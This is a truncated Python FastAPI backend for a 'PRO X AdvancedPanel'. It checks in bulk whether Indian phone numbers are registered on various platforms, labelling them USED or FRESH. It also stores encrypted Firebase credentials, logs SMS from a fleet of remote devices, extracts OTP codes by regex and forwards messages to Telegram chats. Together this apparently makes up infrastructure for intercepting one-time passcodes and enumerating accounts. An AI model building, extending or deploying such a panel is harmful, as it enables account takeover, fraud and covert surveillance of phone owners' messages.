# CLEAN COPY (see ../CLEAN_NOTES.md): app.py moved to backend/, frontend/ is ../frontend.
# Behaviour unchanged except _SAFE_FLAT_ASSETS now also resolves frontend/assets/css|js.
import os
import re
import time
import sqlite3
import asyncio
import hashlib
import json
import random
import logging
import secrets
import threading
from contextlib import suppress
from pathlib import Path
from urllib.parse import quote
from collections import defaultdict, deque
from typing import Optional

import httpx
from cryptography.fernet import Fernet
try:
    from filelock import FileLock, Timeout as FileLockTimeout
except ImportError:
    class FileLockTimeout(TimeoutError):
        pass
    class FileLock:
        def __init__(self, lock_file, timeout=-1):
            self.lock_file = str(lock_file)
            self.timeout = timeout
            self.is_locked = False
            self._fd = None
        def acquire(self, timeout=-1):
            try:
                import fcntl
                self._fd = open(self.lock_file, "a+")
                fcntl.flock(self._fd.fileno(), fcntl.LOCK_EX | fcntl.LOCK_NB)
                self.is_locked = True
            except BlockingIOError:
                if self._fd:
                    self._fd.close()
                    self._fd = None
                raise FileLockTimeout("Lock already held")
            except Exception:
                self.is_locked = True
            return self
        def release(self):
            try:
                if self._fd:
                    import fcntl
                    fcntl.flock(self._fd.fileno(), fcntl.LOCK_UN)
                    self._fd.close()
                    self._fd = None
            except Exception:
                pass
            self.is_locked = False
        def __enter__(self):
            return self.acquire(self.timeout)
        def __exit__(self, exc_type, exc_val, exc_tb):
            self.release()
            return False
from dotenv import load_dotenv

load_dotenv()
from fastapi import FastAPI, Form, HTTPException, Request, Depends, Header
from fastapi.middleware.cors import CORSMiddleware
from fastapi.middleware.gzip import GZipMiddleware
import csv
import io
from fastapi.responses import FileResponse, HTMLResponse, RedirectResponse, StreamingResponse
from fastapi.staticfiles import StaticFiles
from pydantic import BaseModel, Field
try:
    from pydantic import field_validator
except ImportError:
    from pydantic import validator as _pyd_validator
    def field_validator(*fields, **kwargs):
        return _pyd_validator(*fields, allow_reuse=True)

# SPEEDZ_BASE_URL default removed with the old checker: no code in this
# app may call tubesave.in anymore. SPEEDZ_API_KEYS is still read
# harmlessly by get_all_speedz_api_keys() (retired key endpoints only).
API_KEYS = [x.strip() for x in os.getenv("SPEEDZ_API_KEYS", "").split(",") if x.strip()]
API_TIMEOUT = float(os.getenv("API_TIMEOUT", "15"))
MIN_SECONDS_BETWEEN_CHECKS = float(os.getenv("MIN_SECONDS_BETWEEN_CHECKS", "5"))
ALLOWED_ORIGINS = [x.strip() for x in os.getenv("ALLOWED_ORIGINS", "http://127.0.0.1:8000,http://localhost:8000").split(",") if x.strip()]

# NexChecker replaces the old Speed Check (SPEEDZ/tubesave.in) checker.
# The vendored engines live in backend/nexchecker/ (see NEXCHECKER_NOTES.md).
# No check path below may call the SPEEDZ upstream anymore.
try:
    from nexchecker import (
        check_all as _nex_check_all,
    )
    from nexchecker import execute_check as _nex_execute_check
    from nexchecker import list_platforms as _nex_list_platforms
    from nexchecker import resolve_platform as _nex_resolve_platform
    _NEX_AVAILABLE = True
except Exception as _nex_exc:  # pragma: no cover - checker degrades, app stays up
    _NEX_AVAILABLE = False
    _nex_check_all = _nex_execute_check = _nex_list_platforms = _nex_resolve_platform = None
    _nex_import_error = str(_nex_exc)

app = FastAPI(title="PRO X AdvancedPanel API", version="2.0.0", root_path=os.getenv("APP_ROOT_PATH", "").rstrip("/"))
APP_STARTED_AT = time.monotonic()
log = logging.getLogger("prox")
logging.basicConfig(level=os.getenv("LOG_LEVEL", "INFO"))

async def require_dashboard_auth(request: Request, authorization: str | None = Header(default=None), x_api_key: str | None = Header(default=None)):
    expected = os.getenv("DASHBOARD_TOKEN", "").strip()
    viewer = os.getenv("VIEWER_TOKEN", "").strip()
    if not expected:
        # Never open by default: without a token the protected routes are
        # unavailable until DASHBOARD_TOKEN is set on the server.
        raise HTTPException(503, "Dashboard token is not configured on the server. Set DASHBOARD_TOKEN and redeploy.")
    supplied = ""
    supplied_via_query = False
    if authorization and authorization.lower().startswith("bearer "):
        supplied = authorization[7:].strip()
    elif x_api_key:
        supplied = x_api_key.strip()
    elif request.query_params.get("key"):
        # ?key= is kept only for GET requests (exports, SSE/EventSource
        # cannot send headers). Writes must use a Bearer / X-Api-Key header,
        # so the token never travels in a URL for state-changing calls.
        if request.method.upper() not in ("GET", "HEAD", "OPTIONS"):
            raise HTTPException(401, "Unauthorized: use a Bearer or X-Api-Key header for this request")
        supplied = str(request.query_params.get("key") or "").strip()
        supplied_via_query = True
    if supplied and secrets.compare_digest(supplied, expected):
        return True
    if viewer and supplied and secrets.compare_digest(supplied, viewer):
        if request.method.upper() in ("GET", "HEAD", "OPTIONS"):
            return True
        raise HTTPException(403, "Viewer token is read-only; admin DASHBOARD_TOKEN required")
    raise HTTPException(401, "Unauthorized: enter a valid access token")
_HERE = Path(__file__).resolve().parent
_FRONTEND_CANDIDATES = [_HERE, _HERE / "frontend", _HERE.parent / "frontend"]
FRONTEND_DIR = str(next((p for p in _FRONTEND_CANDIDATES if (p / "dashboard.html").is_file()), _HERE))
if Path(FRONTEND_DIR).resolve() != _HERE.resolve():
    app.mount("/frontend", StaticFiles(directory=FRONTEND_DIR), name="frontend")

# PURE-HTML REWRITE (no JavaScript anywhere): the only flat assets left are
# plain CSS files and the PWA manifest. All pages are rendered server-side
# by Python (Jinja2 templates in backend/templates/).
_SAFE_FLAT_ASSETS = {
    "manifest.json",
    "01-tailwind-core.css", "02-checker-panel.css", "03-modals-and-filters.css",
}
app.add_middleware(GZipMiddleware, minimum_size=500)
app.add_middleware(
    CORSMiddleware,
    allow_origins=ALLOWED_ORIGINS,
    allow_credentials=False,
    allow_methods=["GET", "POST", "PUT", "DELETE", "OPTIONS"],
    allow_headers=["Content-Type", "Authorization"],
)

_RATE_BUCKETS: dict = defaultdict(deque)
_RATE_LIMIT_PER_MIN = max(60, int(os.getenv("RATE_LIMIT_PER_MIN", "360")))

@app.middleware("http")
async def _security_and_rate_limit_middleware(request: Request, call_next):
    path = request.url.path or ""
    if path.startswith("/api/") and path not in ("/api/health", "/api/ready", "/api/v3/fleet/stream", "/api/v3/otp/watch", "/api/v3/metrics/stream"):
        client_ip = (request.headers.get("x-forwarded-for", "").split(",")[0].strip() or (request.client.host if request.client else "unknown"))
        now_m = time.monotonic()
        bucket = _RATE_BUCKETS[client_ip]
        while bucket and (now_m - bucket[0]) > 60.0:
            bucket.popleft()
        if len(bucket) >= _RATE_LIMIT_PER_MIN:
            from fastapi.responses import JSONResponse
            return JSONResponse({"ok": False, "detail": "Rate limit exceeded. Slow down and retry shortly."}, status_code=429, headers={"Retry-After": "10"})
        bucket.append(now_m)
    response = await call_next(request)
    response.headers.setdefault("X-Content-Type-Options", "nosniff")
    response.headers.setdefault("X-Frame-Options", "DENY")
    response.headers.setdefault("Referrer-Policy", "no-referrer")
    response.headers.setdefault("Permissions-Policy", "geolocation=(), microphone=(), camera=()")
    return response

@app.exception_handler(Exception)
async def _unhandled_exception_handler(request: Request, exc: Exception):
    log.exception("unhandled_exception path=%s error=%s", request.url.path, type(exc).__name__)
    from fastapi.responses import JSONResponse
    return JSONResponse({"ok": False, "detail": "Internal server error"}, status_code=500)

_last_check = defaultdict(float)
_check_locks = defaultdict(asyncio.Lock)


DB_PATH = os.getenv("CHECKER_DB_PATH", os.path.join(os.path.dirname(__file__), "checker_cache.db"))

class ClosingSQLiteConnection(sqlite3.Connection):
    def __exit__(self, exc_type, exc, tb):
        try:
            return super().__exit__(exc_type, exc, tb)
        finally:
            self.close()

_DB_SCHEMA_READY = False
_DB_SCHEMA_LOCK = threading.Lock()

def _ensure_db_schema(conn):
    global _DB_SCHEMA_READY
    if _DB_SCHEMA_READY:
        return
    with _DB_SCHEMA_LOCK:
        if _DB_SCHEMA_READY:
            return
        conn.execute("PRAGMA journal_mode=WAL")
        conn.execute("CREATE TABLE IF NOT EXISTS check_cache (service TEXT NOT NULL, number TEXT NOT NULL, verdict TEXT NOT NULL, operator TEXT, is_registered INTEGER, in_database INTEGER, checked_at TEXT NOT NULL, PRIMARY KEY(service, number))")
        conn.execute("CREATE TABLE IF NOT EXISTS firebase_accounts (host TEXT PRIMARY KEY, database_url TEXT NOT NULL, encrypted_auth BLOB NOT NULL, updated_at TEXT NOT NULL)")
        conn.execute("CREATE TABLE IF NOT EXISTS firebase_sms_seen (fingerprint TEXT PRIMARY KEY, first_seen_at TEXT NOT NULL)")
        conn.execute("CREATE TABLE IF NOT EXISTS firebase_sms_deliveries (fingerprint TEXT NOT NULL, chat_id TEXT NOT NULL, delivered_at TEXT NOT NULL, PRIMARY KEY(fingerprint,chat_id))")
        conn.execute("CREATE TABLE IF NOT EXISTS firebase_device_baselines (device_key TEXT PRIMARY KEY, established_at TEXT NOT NULL, last_key TEXT)")
        baseline_cols = {r[1] for r in conn.execute("PRAGMA table_info(firebase_device_baselines)")}
        if "last_key" not in baseline_cols:
            conn.execute("ALTER TABLE firebase_device_baselines ADD COLUMN last_key TEXT")
        conn.execute("CREATE TABLE IF NOT EXISTS audit_log (id INTEGER PRIMARY KEY AUTOINCREMENT, at TEXT NOT NULL, actor TEXT NOT NULL, action TEXT NOT NULL, detail TEXT NOT NULL DEFAULT '')")
        conn.execute("CREATE INDEX IF NOT EXISTS idx_audit_at ON audit_log(at)")
        conn.execute("CREATE TABLE IF NOT EXISTS telegram_providers (sender TEXT PRIMARY KEY, selected INTEGER NOT NULL DEFAULT 0)")
        conn.execute("CREATE TABLE IF NOT EXISTS telegram_provider_state (id INTEGER PRIMARY KEY CHECK(id=1), all_selected INTEGER NOT NULL DEFAULT 0)")
        conn.execute("INSERT OR IGNORE INTO telegram_provider_state(id,all_selected) VALUES(1,0)")
        conn.execute("CREATE TABLE IF NOT EXISTS telegram_device_favorites (chat_id TEXT NOT NULL, device_key TEXT NOT NULL, created_at TEXT NOT NULL, PRIMARY KEY(chat_id,device_key))")
        conn.execute("CREATE TABLE IF NOT EXISTS telegram_device_watches (device_key TEXT PRIMARY KEY, enabled INTEGER NOT NULL DEFAULT 1, updated_at TEXT NOT NULL)")
        conn.execute("CREATE TABLE IF NOT EXISTS website_device_favorites (device_id TEXT PRIMARY KEY, updated_at TEXT NOT NULL)")
        conn.execute("CREATE TABLE IF NOT EXISTS device_aliases (device_key TEXT PRIMARY KEY, alias TEXT NOT NULL, updated_at TEXT NOT NULL)")
        conn.execute("CREATE TABLE IF NOT EXISTS device_notes (device_key TEXT PRIMARY KEY, note TEXT NOT NULL, updated_at TEXT NOT NULL)")
        conn.execute("CREATE TABLE IF NOT EXISTS device_tags (device_key TEXT PRIMARY KEY, tag TEXT NOT NULL, updated_at TEXT NOT NULL)")
        conn.execute("CREATE TABLE IF NOT EXISTS sms_event_feed (id INTEGER PRIMARY KEY AUTOINCREMENT, at TEXT NOT NULL, device_key TEXT NOT NULL, device_id TEXT NOT NULL, device_name TEXT NOT NULL, database_host TEXT NOT NULL, sender TEXT NOT NULL, timestamp TEXT NOT NULL, forwarded INTEGER NOT NULL DEFAULT 0)")
        conn.execute("CREATE INDEX IF NOT EXISTS idx_sms_feed_at ON sms_event_feed(at)")
        conn.execute("CREATE TABLE IF NOT EXISTS check_presets (name TEXT PRIMARY KEY, services_json TEXT NOT NULL, updated_at TEXT NOT NULL)")
        conn.execute("CREATE TABLE IF NOT EXISTS system_settings (key TEXT PRIMARY KEY, value TEXT NOT NULL, updated_at TEXT NOT NULL)")
        conn.execute("CREATE TABLE IF NOT EXISTS verified_device_numbers (device_key TEXT NOT NULL, device_id TEXT NOT NULL, host TEXT NOT NULL, phone TEXT NOT NULL, sim_slot INTEGER NOT NULL DEFAULT 0, verified_by TEXT NOT NULL DEFAULT 'PING_SMS', updated_at TEXT NOT NULL, PRIMARY KEY(device_key, sim_slot))")
        conn.execute("CREATE TABLE IF NOT EXISTS verified_ping_dispatched (device_key TEXT NOT NULL, sim_slot INTEGER NOT NULL, dispatched_at TEXT NOT NULL, PRIMARY KEY(device_key, sim_slot))")
        _DB_SCHEMA_READY = True

def db_conn():
    Path(DB_PATH).resolve().parent.mkdir(parents=True, exist_ok=True)
    conn = sqlite3.connect(DB_PATH, timeout=15, factory=ClosingSQLiteConnection)
    conn.execute("PRAGMA busy_timeout=10000")
    conn.execute("PRAGMA foreign_keys=ON")
    conn.execute("PRAGMA synchronous=NORMAL")
    conn.execute("PRAGMA temp_store=MEMORY")
    conn.execute("PRAGMA cache_size=-32000")
    _ensure_db_schema(conn)
    return conn

def audit_event(action: str, detail: str = "", actor: str = "dashboard"):
    from datetime import datetime, timezone
    try:
        with db_conn() as conn:
            conn.execute("INSERT INTO audit_log(at,actor,action,detail) VALUES(?,?,?,?)",
                         (datetime.now(timezone.utc).isoformat(), actor[:80], action[:100], detail[:1000]))
    except Exception as exc:
        log.warning("audit_write_failed action=%s error=%s", action, type(exc).__name__)

CHECKER_JSON_PATH = Path(DB_PATH).resolve().parent / "checker_results.json"
EXTRA_KEYS_JSON_PATH = Path(DB_PATH).resolve().parent / "checker_api_keys.json"
_CHECKER_MEM_CACHE = {}
_CHECKER_FILE_LOCK = threading.Lock()

def _load_checker_json_file() -> dict:
    try:
        if CHECKER_JSON_PATH.is_file():
            data = json.loads(CHECKER_JSON_PATH.read_text(encoding="utf-8"))
            if isinstance(data, dict):
                return data
    except Exception:
        pass
    return {}

def _save_checker_json_file(data: dict) -> None:
    try:
        with _CHECKER_FILE_LOCK:
            CHECKER_JSON_PATH.parent.mkdir(parents=True, exist_ok=True)
            CHECKER_JSON_PATH.write_text(json.dumps(data, indent=2, sort_keys=True), encoding="utf-8")
    except Exception:
        pass

def _hydrate_checker_from_json_on_startup():
    try:
        jdata = _load_checker_json_file()
        with db_conn() as conn:
            for svc_lower, num_map in jdata.items():
                if not isinstance(num_map, dict):
                    continue
                for num, rec in num_map.items():
                    if not isinstance(rec, dict):
                        continue
                    v = str(rec.get("verdict") or "").upper()
                    if v not in ("ACTIVE", "EMPTY"):
                        continue
                    svc_name = str(rec.get("service") or svc_lower)
                    op = rec.get("operator")
                    reg = rec.get("is_registered")
                    indb = rec.get("in_database")
                    at = str(rec.get("checked_at") or "saved")
                    conn.execute(
                        "INSERT OR IGNORE INTO check_cache VALUES (?, ?, ?, ?, ?, ?, ?)",
                        (svc_name, str(num), v, op, None if reg is None else int(bool(reg)), None if indb is None else int(bool(indb)), at),
                    )
    except Exception:
        pass

_hydrate_checker_from_json_on_startup()

def get_all_speedz_api_keys() -> list[str]:
    """Combines SPEEDZ_API_KEYS from .env with any extra keys saved in checker_api_keys.json or SQLite system_settings."""
    keys = list(API_KEYS)
    try:
        if EXTRA_KEYS_JSON_PATH.is_file():
            kdata = json.loads(EXTRA_KEYS_JSON_PATH.read_text(encoding="utf-8"))
            for k in (kdata.get("keys") or []):
                ks = str(k).strip()
                if ks and ks not in keys:
                    keys.append(ks)
    except Exception:
        pass
    try:
        with db_conn() as conn:
            row = conn.execute("SELECT value FROM system_settings WHERE key='extra_speedz_api_keys'").fetchone()
            if row and row[0]:
                for k in str(row[0]).split(","):
                    ks = k.strip()
                    if ks and ks not in keys:
                        keys.append(ks)
    except Exception:
        pass
    return keys

def cache_get(service, number):
    svc_clean = str(service or "").strip()
    num_clean = re.sub(r"\D", "", str(number or ""))[-10:] if len(re.sub(r"\D", "", str(number or ""))) >= 10 else str(number or "").strip()
    with db_conn() as conn:
        row = conn.execute(
            "SELECT service, verdict, operator, is_registered, in_database, checked_at "
            "FROM check_cache WHERE service=? COLLATE NOCASE AND (number=? OR number=?) LIMIT 1",
            (svc_clean, str(number), num_clean),
        ).fetchone()
    if row and row[1] in ("ACTIVE", "EMPTY"):
        return {
            "service": row[0] or svc_clean,
            "number": num_clean or str(number),
            "verdict": row[1],
            "operator": row[2],
            "is_registered": None if row[3] is None else bool(row[3]),
            "in_database": None if row[4] is None else bool(row[4]),
            "cached": True,
            "checked_at": row[5],
        }
    jdata = _load_checker_json_file()
    svc_map = jdata.get(svc_clean.lower()) or {}
    rec = svc_map.get(num_clean) or svc_map.get(str(number))
    if isinstance(rec, dict) and rec.get("verdict") in ("ACTIVE", "EMPTY"):
        return {
            "service": rec.get("service", svc_clean),
            "number": num_clean,
            "verdict": rec["verdict"],
            "operator": rec.get("operator"),
            "is_registered": rec.get("is_registered"),
            "in_database": rec.get("in_database"),
            "cached": True,
            "checked_at": rec.get("checked_at", ""),
        }
    return None

def cache_put(service, number, verdict, operator, registered, in_database):
    # Permanently persist ACTIVE (USED) and EMPTY (FRESH) results in both SQLite and checker_results.json
    if verdict not in ("ACTIVE", "EMPTY"):
        return
    from datetime import datetime, timezone
    now = datetime.now(timezone.utc).isoformat()
    svc_clean = str(service or "").strip()
    digits = re.sub(r"\D", "", str(number or ""))
    num_clean = digits[-10:] if len(digits) >= 10 else str(number or "").strip()
    with db_conn() as conn:
        conn.execute("DELETE FROM check_cache WHERE service=? COLLATE NOCASE AND number=?", (svc_clean, num_clean))
        conn.execute(
            "INSERT OR REPLACE INTO check_cache VALUES (?, ?, ?, ?, ?, ?, ?)",
            (svc_clean, num_clean, verdict, operator, None if registered is None else int(bool(registered)), None if in_database is None else int(bool(in_database)), now),
        )
    jdata = _load_checker_json_file()
    svc_map = jdata.setdefault(svc_clean.lower(), {})
    svc_map[num_clean] = {
        "service": svc_clean,
        "number": num_clean,
        "verdict": verdict,
        "state": "USED" if verdict == "ACTIVE" else "FRESH",
        "operator": operator,
        "is_registered": None if registered is None else bool(registered),
        "in_database": None if in_database is None else bool(in_database),
        "checked_at": now,
    }
    _save_checker_json_file(jdata)

OTP_PATTERNS = [
    (re.compile(r"\b(?:otp|one[\s-]?time\s+pass(?:word|code))\D{0,20}(\d{4,8})\b", re.I), 1.0),
    (re.compile(r"\b(\d{4,8})\D{0,25}(?:is\s+your|is\s+the)\s+(?:otp|code)\b", re.I), 0.95),
    (re.compile(r"verif(?:y|ication)\s+code\D{0,15}(\d{4,8})", re.I), 0.95),
    (re.compile(r"\buse\s+(\d{4,8})\s+to\s+(?:log\s*in|login|verify|sign\s*in)\b", re.I), 0.90),
]

def extract_otp(message: str):
    for pattern, confidence in OTP_PATTERNS:
        match = pattern.search(message or "")
        if match:
            return match.group(1), confidence
    return None, 0.0

class CheckRequest(BaseModel):
    service: str = Field(min_length=1, max_length=80)
    number: str = Field(min_length=10, max_length=20)
    force: bool = False

    @field_validator("service")
    @classmethod
    def clean_service(cls, value):
        value = value.strip()
        if not re.fullmatch(r"[A-Za-z0-9_. -]+", value):
            raise ValueError("Service contains unsupported characters")
        return value

    @field_validator("number")
    @classmethod
    def clean_number(cls, value):
        digits = re.sub(r"\D", "", value)
        if len(digits) == 12 and digits.startswith("91"):
            digits = digits[2:]
        elif len(digits) == 11 and digits.startswith("0"):
            digits = digits[1:]
        if len(digits) < 10 or len(digits) > 15:
            raise ValueError("Enter a valid phone number (10–15 digits)")
        return digits

# --- NexChecker replaced the old Speed Check (SPEEDZ) ---
# The SPEEDZ key scheduler (get_key / acquire_api_key_async) and the
# tubesave.in upstream client (upstream_get) were deleted here: no check
# path may call the old upstream anymore. The old SPEEDZ_API_KEYS env var is
# still read harmlessly by get_all_speedz_api_keys() (used by the retired
# key-management endpoints), but it no longer affects any check.
def _nex_platform_summary() -> dict:
    """NexChecker readiness for /api/health and /api/checker/saved."""
    if not _NEX_AVAILABLE:
        return {"active": 0, "total": 0, "platforms": [],
                "error": "NexChecker engines failed to import"}
    try:
        data = _nex_list_platforms()
        return {"active": data["active_count"], "total": data["total_count"],
                "platforms": data["platforms"]}
    except Exception as exc:
        return {"active": 0, "total": 0, "platforms": [], "error": str(exc)}

@app.get("/api/audit", dependencies=[Depends(require_dashboard_auth)])
async def audit_events(limit: int = 100):
    limit = max(1, min(int(limit), 500))
    with db_conn() as conn:
        rows = conn.execute(
            "SELECT at,actor,action,detail FROM audit_log ORDER BY id DESC LIMIT ?", (limit,)
        ).fetchall()
    return {"events": [{"at": r[0], "actor": r[1], "action": r[2], "detail": r[3]} for r in rows]}

@app.get("/api/health")
async def health():
    with db_conn() as conn:
        accounts = conn.execute("SELECT COUNT(*) FROM firebase_accounts").fetchone()[0]
    token, chats, _ = telegram_settings()
    worker_ok = _worker_is_leader and _firebase_worker_task is not None and not _firebase_worker_task.done()
    db_ok = True
    try:
        with db_conn() as conn:
            conn.execute("SELECT 1").fetchone()
    except Exception:
        db_ok = False
    nex = _nex_platform_summary()
    return {"ok": bool(db_ok), "database_ok": db_ok,
            "api_key_configured": bool(nex["active"]),
            "api_keys_count": nex["active"],
            "nexchecker": {"active_platforms": nex["active"], "total_platforms": nex["total"]},
            "min_seconds_between_checks": MIN_SECONDS_BETWEEN_CHECKS,
            "dashboard_auth_configured": bool(os.getenv("DASHBOARD_TOKEN", "").strip()),
            "worker_running": worker_ok, "worker_leader": bool(_worker_is_leader),
            "registered_accounts": accounts, "telegram_configured": bool(token and chats)}

@app.get("/api/ready")
async def readiness():
    """Readiness probe: confirms the API can reach its configured local database."""
    try:
        with db_conn() as conn:
            conn.execute("SELECT 1").fetchone()
        return {"ready": True, "database_ok": True}
    except Exception as exc:
        log.error("readiness_failed error=%s", type(exc).__name__)
        return {"ready": False, "database_ok": False}

@app.get("/api/metrics")
async def runtime_metrics():
    """Small, non-sensitive process metrics for deployment monitoring."""
    with db_conn() as conn:
        account_count = conn.execute("SELECT COUNT(*) FROM firebase_accounts").fetchone()[0]
    return {
        "uptime_seconds": round(time.monotonic() - APP_STARTED_AT, 2),
        "worker_running": bool(_worker_is_leader and _firebase_worker_task is not None and not _firebase_worker_task.done()),
        "registered_accounts": account_count,
    }

@app.get("/api/me")
async def account_info():
    # The old Speed Check upstream account endpoint is gone with SPEEDZ.
    # Return local NexChecker status instead (no upstream call).
    nex = _nex_platform_summary()
    return {"ok": True, "service": "prox-nexchecker", "checker": "nexchecker",
            "active_platforms": nex["active"], "total_platforms": nex["total"]}

@app.get("/api/services")
async def services():
    # Checker service list is now the NexChecker platform list (labels the
    # checker UI renders as tiles / dropdown options).
    nex = _nex_platform_summary()
    labels = [p["label"] for p in nex["platforms"]]
    return {"services": labels, "platforms": nex["platforms"],
            "active_count": nex["active"], "total_count": nex["total"]}

@app.post("/api/check", dependencies=[Depends(require_dashboard_auth)])
async def check_number(payload: CheckRequest, request: Request):
    # Check persistent cache FIRST (0ms response, no rate limit applied to saved numbers!)
    if not payload.force:
        cached = cache_get(payload.service, payload.number)
        if cached:
            return cached
    if len(_check_locks) > 5000:
        unlocked = [k for k, lk in _check_locks.items() if not lk.locked()]
        for k in unlocked[:2500]:
            _check_locks.pop(k, None)
    lock_key = (payload.service.casefold(), payload.number)
    async with _check_locks[lock_key]:
        if not payload.force:
            cached = cache_get(payload.service, payload.number)
            if cached:
                return cached
        return await _check_number_nex(payload)

async def _check_number_nex(payload):
    """Single check via the vendored NexChecker engines.

    Same request/response shape as the old Speed Check handler
    ({service, number, verdict ACTIVE/EMPTY/UNKNOWN, operator,
    is_registered, in_database, cached}) so the checker UI, bulk check,
    matrix and find-fresh keep working unchanged. Every service the old
    UI listed now resolves to a NexChecker platform (see registry
    SERVICE_ALIASES) — a 400 only happens for a genuinely unknown name.
    Platforms that need setup answer UNKNOWN with a setup_hint instead of
    a fake verdict.
    """
    if not _NEX_AVAILABLE:
        raise HTTPException(503, "NexChecker engines failed to import on this server")
    platform = _nex_resolve_platform(payload.service)
    if platform is None:
        supported = ", ".join(p["label"] for p in _nex_list_platforms()["platforms"])
        raise HTTPException(400, f"Unknown checker platform '{payload.service}'. Supported: {supported}")
    result = await _nex_execute_check(platform, payload.number)
    status = str(result.get("status", "UNKNOWN")).upper()
    if status == "REGISTERED" or result.get("registered") is True:
        verdict, is_registered, in_database = "ACTIVE", True, True
    elif status == "NOT_REGISTERED" or result.get("fresh") is True:
        verdict, is_registered, in_database = "EMPTY", False, False
    else:
        verdict, is_registered, in_database = "UNKNOWN", None, None
    operator = result.get("operator")
    if verdict in ("ACTIVE", "EMPTY"):
        cache_put(payload.service, payload.number, verdict, operator, is_registered, in_database)
    out = {
        "service": payload.service,
        "number": payload.number,
        "verdict": verdict,
        "operator": operator,
        "is_registered": is_registered,
        "in_database": in_database,
        "cached": False,
        "platform": platform,
        "latency_ms": result.get("latency_ms"),
    }
    if result.get("detail"):
        out["detail"] = result["detail"]
    if verdict == "UNKNOWN":
        out["detail"] = result.get("error") or result.get("setup_hint") or "Check returned no conclusive verdict"
        if result.get("setup_hint"):
            out["setup_hint"] = result["setup_hint"]
    return out


# --- NexChecker API (new routes) ---

class NexCheckRequest(BaseModel):
    platform: str = Field(default="", max_length=40)
    phone: str = Field(default="", max_length=20)
    number: str = Field(default="", max_length=20)
    service: str = Field(default="", max_length=40)
    timeout: float = Field(default=25.0, ge=5.0, le=90.0)

class NexCheckAllRequest(BaseModel):
    phone: str = Field(default="", max_length=20)
    number: str = Field(default="", max_length=20)
    timeout: float = Field(default=25.0, ge=5.0, le=90.0)

def _nex_clean_phone(value: str) -> str:
    digits = re.sub(r"\D", "", str(value or ""))
    if len(digits) == 12 and digits.startswith("91"):
        digits = digits[2:]
    elif len(digits) == 11 and digits.startswith("0"):
        digits = digits[1:]
    if len(digits) != 10 or not digits.startswith(("6", "7", "8", "9")):
        raise HTTPException(400, "Invalid 10-digit Indian mobile number")
    return digits

@app.get("/api/nex/platforms", dependencies=[Depends(require_dashboard_auth)])
async def nex_platforms():
    """List every NexChecker platform with honest active/needs_setup status."""
    if not _NEX_AVAILABLE:
        raise HTTPException(503, "NexChecker engines failed to import on this server")
    return _nex_list_platforms()

@app.post("/api/nex/check", dependencies=[Depends(require_dashboard_auth)])
async def nex_check(payload: NexCheckRequest):
    """Single NexChecker check: one platform + one mobile number."""
    if not _NEX_AVAILABLE:
        raise HTTPException(503, "NexChecker engines failed to import on this server")
    key = _nex_resolve_platform(payload.platform or payload.service)
    if key is None:
        supported = ", ".join(p["label"] for p in _nex_list_platforms()["platforms"])
        raise HTTPException(400, f"Unknown platform '{payload.platform or payload.service}'. Supported: {supported}")
    phone = _nex_clean_phone(payload.phone or payload.number)
    result = await _nex_execute_check(key, phone)
    status = str(result.get("status", "UNKNOWN")).upper()
    return {
        "success": status in ("REGISTERED", "NOT_REGISTERED"),
        "platform": key,
        "phone": phone,
        "registered": bool(result.get("registered")) or status == "REGISTERED",
        "fresh": bool(result.get("fresh")) or status == "NOT_REGISTERED",
        **result,
    }

@app.post("/api/nex/check-all", dependencies=[Depends(require_dashboard_auth)])
async def nex_check_all(payload: NexCheckAllRequest):
    """Check one number against every NexChecker platform in parallel."""
    if not _NEX_AVAILABLE:
        raise HTTPException(503, "NexChecker engines failed to import on this server")
    phone = _nex_clean_phone(payload.phone or payload.number)
    result = await _nex_check_all(phone, timeout=payload.timeout)
    return {"success": True, "phone": phone, **result}


@app.get("/api/checker/saved")
async def get_all_saved_checker_results():
    """Returns all permanently saved check results so the Checker UI immediately shows USED / FRESH without re-checking."""
    by_service = defaultdict(dict)
    jdata = _load_checker_json_file()
    for svc_l, nmap in jdata.items():
        if isinstance(nmap, dict):
            for num, rec in nmap.items():
                if isinstance(rec, dict) and rec.get("verdict") in ("ACTIVE", "EMPTY"):
                    by_service[svc_l][num] = rec
    with db_conn() as conn:
        rows = conn.execute("SELECT service, number, verdict, operator, is_registered, in_database, checked_at FROM check_cache").fetchall()
    for svc, num, verdict, op, reg, indb, at in rows:
        if verdict not in ("ACTIVE", "EMPTY"):
            continue
        digits = re.sub(r"\D", "", str(num or ""))
        n10 = digits[-10:] if len(digits) >= 10 else str(num)
        by_service[str(svc).lower()][n10] = {
            "service": svc,
            "number": n10,
            "verdict": verdict,
            "state": "USED" if verdict == "ACTIVE" else "FRESH",
            "operator": op,
            "is_registered": None if reg is None else bool(reg),
            "in_database": None if indb is None else bool(indb),
            "checked_at": at,
        }
    nex = _nex_platform_summary()
    return {
        "ok": True,
        "api_keys_count": nex["active"],
        "min_seconds_per_key": 0,
        "effective_interval_ms": 0,
        "checker": "nexchecker",
        "nexchecker": {"active_platforms": nex["active"], "total_platforms": nex["total"]},
        "saved_by_service": dict(by_service),
    }


class ExtraCheckerKeysRequest(BaseModel):
    keys: list[str] = Field(default_factory=list)


@app.post("/api/checker/keys", dependencies=[Depends(require_dashboard_auth)])
async def add_extra_checker_api_keys(payload: ExtraCheckerKeysRequest):
    """Retired: Speed Check (SPEEDZ) keys are no longer used — NexChecker
    needs no keys. Kept only so old clients do not crash; stored keys are
    never read by any check. See NEXCHECKER_NOTES.md."""
    from datetime import datetime, timezone
    clean_new = [k.strip() for k in payload.keys if k and k.strip()]
    existing_extra = []
    try:
        if EXTRA_KEYS_JSON_PATH.is_file():
            existing_extra = json.loads(EXTRA_KEYS_JSON_PATH.read_text(encoding="utf-8")).get("keys") or []
    except Exception:
        existing_extra = []
    merged = list(dict.fromkeys([*existing_extra, *clean_new]))
    try:
        EXTRA_KEYS_JSON_PATH.write_text(json.dumps({"keys": merged}, indent=2), encoding="utf-8")
    except Exception:
        pass
    with db_conn() as conn:
        conn.execute(
            "INSERT INTO system_settings(key,value,updated_at) VALUES('extra_speedz_api_keys',?,?) "
            "ON CONFLICT(key) DO UPDATE SET value=excluded.value, updated_at=excluded.updated_at",
            (",".join(merged), datetime.now(timezone.utc).isoformat()),
        )
    total_keys = get_all_speedz_api_keys()
    return {
        "ok": True,
        "api_keys_count": len(total_keys),
        "effective_interval_ms": int(max(600, (5100 / max(1, len(total_keys))))),
    }


# Server-side Firebase polling: account credentials are encrypted at rest.
def _fernet():
    key = os.getenv("PROX_CREDENTIAL_ENCRYPTION_KEY", "").strip()
    key_path = Path(DB_PATH).resolve().parent / ".prox_credential.key"
    if key:
        try:
            return Fernet(key.encode())
        except Exception:
            raise RuntimeError("PROX_CREDENTIAL_ENCRYPTION_KEY must be a valid Fernet key")
    if not key_path.exists():
